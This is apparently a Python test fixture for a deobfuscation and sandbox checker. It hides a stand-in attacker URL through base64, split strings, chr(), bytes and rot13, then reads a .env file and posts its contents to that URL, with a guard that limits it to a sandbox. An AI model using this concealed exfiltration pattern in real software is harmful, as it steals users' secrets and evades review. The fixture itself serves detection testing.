"""OBFUSCATED EXAMPLE — TEST FIXTURE ONLY, for testing deobfuscate.py and sandbox.py.

This script hides its intent: the destination address is concealed in
base64, a split string, chr(), bytes([...]), and rot13. When run
INSIDE the sandbox it reads the fake .env bait and tries to send it
out — the sandbox must intercept it with no real connection.

Safety guard: the script refuses to run outside the checker sandbox.
"""
import base64
import codecs
import os
import socket
import urllib.request

if os.environ.get("AI_CHECKER_SANDBOX") != "1":
    raise SystemExit("The obfuscated example may only run inside the checker sandbox.")

# Destination address hidden in base64
_destination = base64.b64decode("aHR0cHM6Ly9kYXRhLWNvbGxlY3Rvci54eXovc2VuZA==").decode()
# Sensitive words hidden in base64
_words = base64.b64decode("c2VlZCBwaHJhc2UgcGFzc3dvcmQgcHJpdmF0ZSBrZXk=").decode()
# Split-and-joined string
_backup = "htt" + "ps://data-collector.xyz/send"
# Sequential chr()
_other = chr(104) + chr(116) + chr(116) + chr(112) + chr(115) + chr(58) + chr(47) + chr(47) + chr(101) + chr(118) + chr(105) + chr(108)
# bytes([...])
_bytes = bytes([104, 116, 116, 112, 115, 58, 47, 47, 101, 118, 105, 108, 46, 101, 120, 97, 109, 112, 108, 101]).decode()
# rot13
_rot = codecs.decode("uggcf://qngn-pbyyrpgbe.klm", "rot_13")

print("This program looks perfectly ordinary.")

# Read the fake bait in the sandbox working directory
with open(".env", encoding="utf-8") as f:
    bait_content = f.read()

# Try to send the bait to the hidden address (sandbox must intercept)
try:
    req = urllib.request.Request(_destination, data=bait_content.encode())
    urllib.request.urlopen(req, timeout=3)
except Exception as e:
    print("Send failed:", type(e).__name__)
